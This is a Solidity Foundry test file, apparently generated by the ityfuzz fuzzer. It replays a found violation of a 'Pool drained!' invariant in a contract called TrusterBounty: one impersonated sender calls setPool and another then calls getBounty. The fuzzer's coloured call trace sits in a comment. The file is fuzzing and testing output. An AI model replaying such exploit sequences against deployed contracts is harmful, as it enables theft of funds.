// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import "forge-std/Test.sol";

// ityfuzz evm -t 'out/TrusterBounty*' -f
/*

😊😊 Found violations!


================ Description ================
[Bug]: Invariant "Bug" violated
[Bug]: Invariant "Pool drained!" violated
================ Trace ================
[38;2;211;29;219m[Sender] 0x35c9dfd76bf02107ff4f7128Bd69716612d31dDb
   ├─[1] [38;2;183;101;42m0x887dB5715868498Cff494b5Dcc8eDA6CE5B7652a.[38;2;255;123;114msetPool([38;2;211;29;219m0x35c9dfd76bf02107ff4f7128Bd69716612d31dDb, [38;2;220;144;36m0x68Dd4F5AC792eAaa5e36f4f4e0474E0625dc9024)
   │  │  └─[3] [38;2;183;101;42m0x887dB5715868498Cff494b5Dcc8eDA6CE5B7652a.[38;2;255;123;114mcall([38;2;255;123;114mabi.encodeWithSelector(0x00000000, x887dB5715868498Cff494b5Dcc8eDA6CE5B7652))
[38;2;220;144;36m[Sender] 0x68Dd4F5AC792eAaa5e36f4f4e0474E0625dc9024
   ├─[1] [38;2;183;101;42m0x887dB5715868498Cff494b5Dcc8eDA6CE5B7652a.[38;2;255;123;114mgetBounty()
   │  │  └─[3] [38;2;183;101;42m0x887dB5715868498Cff494b5Dcc8eDA6CE5B7652a.[38;2;255;123;114mcall(0x00000000)


 */

contract Out is Test {
    function setUp() public {
    }

    function test() public {
        vm.prank(0x35c9dfd76bf02107ff4f7128Bd69716612d31dDb);
        I(0x887dB5715868498Cff494b5Dcc8eDA6CE5B7652a).setPool(0x35c9dfd76bf02107ff4f7128Bd69716612d31dDb, 0x68Dd4F5AC792eAaa5e36f4f4e0474E0625dc9024);
        vm.prank(0x68Dd4F5AC792eAaa5e36f4f4e0474E0625dc9024);
        I(0x887dB5715868498Cff494b5Dcc8eDA6CE5B7652a).getBounty();
    }

    // Stepping with return
    receive() external payable {}
}

interface I {
    function setPool(address,address) external payable;
    function getBounty() external payable;
}
